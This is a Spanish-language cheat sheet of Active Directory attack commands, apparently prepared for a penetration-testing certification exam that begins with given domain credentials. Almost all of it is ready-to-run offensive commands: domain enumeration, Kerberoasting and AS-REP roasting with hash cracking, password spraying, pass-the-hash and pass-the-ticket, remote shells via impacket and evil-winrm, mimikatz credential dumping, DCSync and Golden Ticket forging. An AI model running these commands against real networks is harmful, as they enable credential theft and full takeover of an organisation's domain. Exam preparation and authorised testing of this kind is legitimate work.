# Comandos — Active Directory

> En el examen el set AD empieza en **assumed breach**: te dan `usuario:contraseña` del dominio. Vale 40 pts (10+10+20). Objetivo: enumerar → moverse lateral → comprometer el DC.
> Variables: `$DC` (IP del controlador), `$DOMAIN` (ej. `corp.local`), `$USER`, `$PASS`.

## Preparación

```bash
# Resolución de nombres
echo "$DC  dc01.$DOMAIN $DOMAIN" | sudo tee -a /etc/hosts
# Sincroniza la hora con el DC (Kerberos falla con desfase)
sudo ntpdate $DC   # o: sudo rdate -n $DC
export USER=jdoe PASS='Password1' DOMAIN=corp.local DC=10.10.10.10
```

## Enumeración inicial con credenciales

```bash
# netexec (crackmapexec)
nxc smb $DC -u $USER -p $PASS
nxc smb $DC -u $USER -p $PASS --users
nxc smb $DC -u $USER -p $PASS --groups
nxc smb $DC -u $USER -p $PASS --shares
nxc smb $DC -u $USER -p $PASS --pass-pol
# LDAP
nxc ldap $DC -u $USER -p $PASS --users
ldapsearch -x -H ldap://$DC -D "$USER@$DOMAIN" -w "$PASS" -b "DC=corp,DC=local"
# enum4linux-ng
enum4linux-ng -A -u $USER -p $PASS $DC
```

## BloodHound (mapa del dominio)

```bash
# Recolección remota desde Kali
bloodhound-python -u $USER -p "$PASS" -d $DOMAIN -ns $DC -c All --zip
# o SharpHound.exe / SharpHound.ps1 en la víctima:
#   Invoke-BloodHound -CollectionMethod All
# Carga el .zip en BloodHound y busca rutas a Domain Admins
```

---

## Ataques Kerberos

### Kerberoasting (cuentas de servicio con SPN)

```bash
impacket-GetUserSPNs $DOMAIN/$USER:$PASS -dc-ip $DC -request -outputfile kerb.hash
# o:
nxc ldap $DC -u $USER -p $PASS --kerberoasting kerb.hash
john --wordlist=/usr/share/wordlists/rockyou.txt kerb.hash
hashcat -m 13100 kerb.hash rockyou.txt
```

### AS-REP Roasting (usuarios sin preauth)

```bash
impacket-GetNPUsers $DOMAIN/ -usersfile users.txt -dc-ip $DC -no-pass -outputfile asrep.hash
impacket-GetNPUsers $DOMAIN/$USER:$PASS -request -dc-ip $DC
hashcat -m 18200 asrep.hash rockyou.txt
```

### Pass-the-Hash / Pass-the-Ticket

```bash
nxc smb $DC -u $USER -H <nthash>
impacket-psexec $DOMAIN/$USER@$DC -hashes :<nthash>
evil-winrm -i $DC -u $USER -H <nthash>
# Ticket (desde mimikatz/rubeus)
export KRB5CCNAME=ticket.ccache
impacket-psexec -k -no-pass $DOMAIN/$USER@dc01.$DOMAIN
```

---

## Password spraying (reutilización)

```bash
nxc smb $DC -u users.txt -p 'Season2026!' --continue-on-success
# ¡Cuidado con bloqueos! mira pass-pol antes.
```

## Shell en un host del dominio

```bash
impacket-psexec $DOMAIN/$USER:$PASS@$IP
impacket-wmiexec $DOMAIN/$USER:$PASS@$IP      # más sigiloso, sin servicio
impacket-smbexec $DOMAIN/$USER:$PASS@$IP
evil-winrm -i $IP -u $USER -p $PASS
```

## Volcado de credenciales en un host comprometido

```bash
# Local (SAM)
nxc smb $IP -u admin -p $PASS --sam
nxc smb $IP -u admin -p $PASS --lsa
# En la víctima: mimikatz
privilege::debug
sekurlsa::logonpasswords
lsadump::sam
```

---

## Comprometer el dominio

### DCSync (con privilegios de replicación / DA)

```bash
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC
impacket-secretsdump $DOMAIN/$USER@$DC -hashes :<nthash>
# mimikatz
lsadump::dcsync /domain:corp.local /user:Administrator
```

### Golden Ticket (tras obtener krbtgt)

```bash
# Necesitas el hash NTLM de krbtgt y el SID del dominio
impacket-ticketer -nthash <krbtgt_hash> -domain-sid <SID> -domain $DOMAIN Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass $DOMAIN/Administrator@dc01.$DOMAIN
```

---

## Trucos útiles

```bash
# Validar credenciales masivamente sobre varios hosts
nxc smb 10.10.10.0/24 -u $USER -p $PASS
# RID brute (usuarios sin autenticar)
nxc smb $DC -u '' -p '' --rid-brute
# GPP cpassword en SYSVOL (gpp-decrypt)
# Delegación (unconstrained/constrained/RBCD) → revisar en BloodHound
```

> Flujo típico examen AD: assumed breach → BloodHound → Kerberoast/AS-REP o spraying → host con credenciales admin locales → secretsdump → DCSync en el DC.
